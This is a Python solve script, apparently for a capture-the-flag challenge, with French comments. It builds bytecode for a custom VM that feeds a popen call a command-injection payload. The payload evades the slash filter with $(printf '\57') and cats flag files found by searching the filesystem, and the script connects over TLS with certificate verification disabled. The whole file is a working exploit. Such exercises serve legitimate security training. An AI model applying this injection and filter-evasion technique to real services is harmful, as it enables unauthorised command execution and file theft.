#!/usr/bin/env python3
# Exploit "komisergio--koutammakou" (tata) — injection de commande via popen.
# Instance live en TLS: python3 solve.py 34uxvxxfeqbdipih.t.ctf.tg 1337 --ssl
import socket, ssl, sys, time, re

def build_plan(name: bytes) -> bytes:
    assert 1 <= len(name) <= 255
    #  0x08 [len][octets] : push name -> mem (reg = 0x800-len)
    #  0x09 [len][0x01]   : copie mem+reg -> slot1 (le nom de l'outil)
    #  0x0c 0x05 0x00     : popen("../<name>") ; 1re ligne stdout -> slot2
    #  0x0b 0x02 0x00     : slot2 -> slot0
    #  0x0c 0x00 0xfe     : imprime slot0 (254 o) sur le socket
    #  0x13               : halt
    return (bytes([0x08, len(name)]) + name +
            bytes([0x09, len(name), 0x01, 0x0c, 0x05, 0x00,
                   0x0b, 0x02, 0x00, 0x0c, 0x00, 0xfe, 0x13]))

def main(host, port, use_ssl):
    S = r"$(printf '\57')"   # genere '/' (strippe par sanitize)
    name = ("date 1>&2;cat flag* " + S + "flag* " + S + "*flag*;"
            "find " + S + " -maxdepth 4 -iname 'flag*' -exec cat {} +").encode()
    plan = build_plan(name)
    print(f"[*] name ({len(name)}B): {name.decode()}")
    raw = socket.create_connection((host, port), timeout=25)
    if use_ssl:
        ctx = ssl.create_default_context()
        ctx.check_hostname = False; ctx.verify_mode = ssl.CERT_NONE
        s = ctx.wrap_socket(raw, server_hostname=host)
    else:
        s = raw
    s.settimeout(25)
    time.sleep(0.5)
    try: sys.stdout.write(s.recv(4096).decode(errors="replace"))
    except Exception: pass
    s.sendall(f"{len(plan)}\n".encode())   # taille d'abord
    time.sleep(1.0)                          # PAUSE: scanf ne lit que la taille
    s.sendall(plan)                          # puis le plan
    data = b""
    while True:
        try: c = s.recv(8192)
        except Exception: break
        if not c: break
        data += c
    s.close()
    out = data.decode(errors="replace")
    print(out.replace("\x00", ""))
    for f in dict.fromkeys(x for x in re.findall(r"NCTF\{[^}]*\}", out)
                           if "fanion_decoratif" not in x):
        print("[+] FLAG:", f)

if __name__ == "__main__":
    main(sys.argv[1], int(sys.argv[2]), "--ssl" in sys.argv)
